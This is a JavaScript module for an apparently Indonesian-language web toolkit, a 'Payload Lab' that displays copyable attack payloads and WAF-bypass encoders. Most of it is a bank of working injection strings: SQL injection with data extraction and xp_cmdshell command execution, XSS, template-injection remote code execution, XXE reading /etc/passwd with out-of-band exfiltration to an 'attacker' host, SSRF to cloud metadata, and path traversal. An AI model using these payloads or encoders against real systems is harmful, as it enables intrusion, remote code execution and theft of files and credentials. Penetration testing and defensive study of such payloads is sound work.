import { h as T } from '../../core.js';

export const meta = {
  id: 'payload-lab',
  name: 'Payload Lab',
  cat: 'keamanan',
  icon: '🧪',
  desc: 'Kumpulan payload uji SQLi, XSS, SSTI, XXE, SSRF, LFI + encoder bypass WAF.',
  keywords: 'sqli,xss,ssti,xxe,ssrf,lfi,payload,waf bypass,injection,redteam',
  since: '6.23.0',
};

const BANK = {
  sqli: {
    nama: 'SQL Injection',
    butir: [
      ['Deteksi error', "' ; SELECT 1 --", 'MySQL/Postgres: memancing pesan error'],
      ['UNION 3 kolom', "' UNION SELECT NULL,NULL,NULL -- -", 'Jumlah kolom harus cocok dulu'],
      ['UNION ekstrak', "' UNION SELECT 1,user(),database() -- -", 'MySQL/MariaDB'],
      ['Boolean buta', "' AND 1=1 -- -", 'Bandingkan dengan 1=2 untuk melihat beda respons'],
      ['Time-based MySQL', "' AND SLEEP(5) -- -", 'Kalau respons melambat 5 detik, injeksi masuk'],
      ['Time-based Postgres', "'; SELECT pg_sleep(5) -- -", 'Postgres'],
      ['Error-based', "' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(version(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a) -- -", 'MySQL, memaksa error yang memuat versi'],
      ['Stacked (MSSQL)', "'; EXEC xp_cmdshell 'whoami' -- -", 'Hanya kalau stacked query diizinkan'],
    ],
  },
  xss: {
    nama: 'XSS',
    butir: [
      ['Polyglot', "'\"><img src=x onerror=alert(1)>", 'Menembus konteks atribut dan tag'],
      ['SVG', '<svg onload=alert(1)>', 'Konteks HTML'],
      ['Konteks atribut', '" onmouseover="alert(1)', 'Kalau input masuk ke dalam atribut'],
      ['Konteks JS string', "';alert(1);//", 'Kalau input masuk ke string JS'],
      ['Tanpa kurung', '<img src=x onerror=alert`1`>', 'Kalau tanda kurung difilter'],
      ['DOM', '#<img src=x onerror=alert(1)>', 'Untuk sink DOM berbasis hash'],
    ],
  },
  ssti: {
    nama: 'SSTI',
    butir: [
      ['Jinja2/Twig deteksi', '{{7*7}}', 'Kalau keluar 49, template-nya dieksekusi'],
      ['Jinja2 RCE', "{{ cycler.__init__.__globals__.os.popen('id').read() }}", 'Jinja2 tanpa sandbox'],
      ['Twig', "{{['id']|filter('system')}}", 'Twig PHP'],
      ['Freemarker', '<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}', 'Java Freemarker'],
    ],
  },
  xxe: {
    nama: 'XXE',
    butir: [
      ['Baca file', '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/passwd">]><r>&x;</r>', 'Pengunggah XML tanpa proteksi DTD'],
      ['SSRF lewat XXE', '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "http://127.0.0.1:80/">]><r>&x;</r>', 'Server mengambil URL internal'],
      ['OOB parameter entity', '<?xml version="1.0"?><!DOCTYPE r [<!ENTITY % p SYSTEM "http://attacker/o.dtd"> %p;]>', 'Eksfiltrasi keluar'],
    ],
  },
  ssrf: {
    nama: 'SSRF & LFI',
    butir: [
      ['Metadata AWS', 'http://169.254.169.254/latest/meta-data/', 'Layanan metadata cloud'],
      ['IPv6-mapped', 'http://[::ffff:169.254.169.254]/', 'Bypass filter IPv4'],
      ['Desimal', 'http://2852039166/', '169.254.169.254 dalam desimal'],
      ['Heksa', 'http://0xa9.0xfe.0xa9.0xfe/', 'Bentuk heksa'],
      ['Octal', 'http://0251.0376.0251.0376/', 'Bentuk oktal'],
      ['Path traversal', '../../../../etc/passwd', 'LFI dasar'],
      ['Traversal terfilter', '....//....//etc/passwd', 'Mengakali filter sekali ganti'],
      ['Null byte (lama)', '../../etc/passwd%00.jpg', 'Hanya untuk PHP versi tua'],
    ],
  },
};

const ENCODER = [
  ['url', 'URL encode', (s) => encodeURIComponent(s)],
  ['double', 'URL encode dua kali', (s) => encodeURIComponent(encodeURIComponent(s))],
  ['html', 'HTML entity', (s) => [...s].map((c) => '&#' + c.codePointAt(0) + ';').join('')],
  ['hex', 'Hex', (s) => [...new TextEncoder().encode(s)].map((b) => b.toString(16).padStart(2, '0')).join('')],
  ['case', 'Ganti besar-kecil (SeLeCt)', (s) => [...s].map((c, i) => (i % 2 ? c.toUpperCase() : c.toLowerCase())).join('')],
  ['komentar', 'Sisip komentar SQL', (s) => s.replace(/\s+/g, '/**/')],
  ['unicode', 'Unicode escape', (s) => [...s].map((c) => '\\u' + c.codePointAt(0).toString(16).padStart(4, '0')).join('')],
];

export function render(root) {
  const inKategori = T.select(Object.keys(BANK).map((k) => [k, BANK[k].nama]), 'sqli');
  const box = T.out();
  const inBebas = T.input('text', 'payload buatan sendiri (opsional)');
  const inEnc = T.select([['', 'tanpa encoder']].concat(ENCODER.map(([id, nama]) => [id, nama])), '');

  function tampilBank() {
    const kat = BANK[inKategori.value];
    T.show(box, '');
    const wrap = T.el('<div></div>');
    wrap.innerHTML = kat.butir.map(([nama, payload, ket]) =>
      '<div style="border:1px solid var(--line);border-radius:10px;padding:9px 11px;margin-bottom:9px">'
      + '<div style="font-size:12.5px;font-weight:700">' + T.esc(nama) + '</div>'
      + '<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:11.5px;margin:6px 0">' + T.esc(payload) + '</pre>'
      + '<div class="hint" style="line-height:1.5">' + T.esc(ket) + '</div></div>').join('');
    box.appendChild(wrap);

    kat.butir.slice(0, 4).forEach(([nama, payload]) => {
      box.appendChild(T.row(T.copyBtn(() => payload, 'Salin: ' + nama.slice(0, 18))));
    });
    box.appendChild(T.el('<p class="hint" style="margin-top:8px;line-height:1.6">Payload ini contoh umum, bukan jaminan tembus. Setiap target punya filter sendiri — itu yang diuji, bukan yang dijanjikan.</p>'));
  }

  function transformasi() {
    const s = inBebas.value.trim();
    if (!s) { T.notice(box, T.esc('Isi payload dulu di kolom "payload buatan sendiri".'), 'info'); return; }
    if (!inEnc.value) { T.notice(box, T.esc('Pilih encoder dulu.'), 'info'); return; }
    const enc = ENCODER.find(([id]) => id === inEnc.value);
    const hasil = enc[2](s);
    T.show(box, '');
    box.appendChild(T.el('<div style="font-size:12.5px;color:var(--mut);margin-bottom:6px">' + T.esc(enc[1]) + ':</div>'));
    box.appendChild(T.el('<pre class="pre" style="white-space:pre-wrap;word-break:break-all;font-size:12px;margin:0">' + T.esc(hasil) + '</pre>'));
    box.appendChild(T.row(T.copyBtn(() => hasil, 'Salin hasil')));
    box.appendChild(T.el('<p class="hint" style="margin-top:8px;line-height:1.6">Encoder mengubah bentuk, bukan logika. WAF modern juga menormalkan URL/HTML, jadi urutan lapis penting — coba satu per satu, catat mana yang lolos.</p>'));
  }

  root.appendChild(T.field('Kategori payload', inKategori, 'Pilih jenis uji yang mau dipakai.'));
  inKategori.addEventListener('change', tampilBank);
  root.appendChild(T.btn('Tampilkan payload', tampilBank, true));
  root.appendChild(T.el('<div class="divider" style="margin:16px 0"></div>'));
  root.appendChild(T.field('Payload buatan sendiri', inBebas, 'Tempel payload, lalu pilih encoder untuk mengubah bentuknya.'));
  root.appendChild(T.field('Encoder', inEnc, 'Berguna untuk melewati filter yang mencocokkan teks mentah.'));
  root.appendChild(T.btn('Encode', transformasi, true));
  root.appendChild(box);
  root.appendChild(T.el('<p class="hint" style="margin-top:14px;line-height:1.6">Semua teks, nol permintaan jaringan. Uji hanya pada sistem yang kamu punya izin untuk uji.</p>'));
}
